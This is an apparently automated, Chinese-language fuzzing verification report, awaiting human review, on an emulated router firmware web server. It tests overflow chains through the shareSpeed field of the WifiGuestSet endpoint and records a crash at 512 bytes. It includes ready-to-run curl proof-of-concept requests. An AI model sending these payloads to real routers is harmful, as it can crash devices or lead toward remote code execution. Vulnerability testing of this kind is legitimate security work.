# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261228e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全；
> `auth-required` 表示被登录页/401/403 挡住，请求没进入业务 handler。

## 链 0 · `fromSetWifiGusetBasic` → strcpy[bof]

- 结论：**动态崩溃**
- 源：websGetVar(shareSpeed) · via `Var` · 端点 `WifiGuestSet`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `shareSpeed` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `shareSpeed` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `shareSpeed` = `AAAAAAAAAAAAAA…（512B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/WifiGuestSet" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "shareSpeed=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

## 链 1 · `fromSetWifiGusetBasic` → printf[bof]

- 结论：**未打出崩溃**
- 源：websGetVar(shareSpeed) · via `Var` · 端点 `WifiGuestSet`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `shareSpeed` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `shareSpeed` = `AAAAAAAAAAAAAA…（200B）` | 未崩溃 |  |
| `shareSpeed` = `AAAAAAAAAAAAAA…（512B）` | 未崩溃 |  |
| `shareSpeed` = `AAAAAAAAAAAAAA…（1024B）` | 未崩溃 |  |
| `shareSpeed` = `AAAAAAAAAAAAAA…（2048B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/WifiGuestSet" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "shareSpeed=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
```

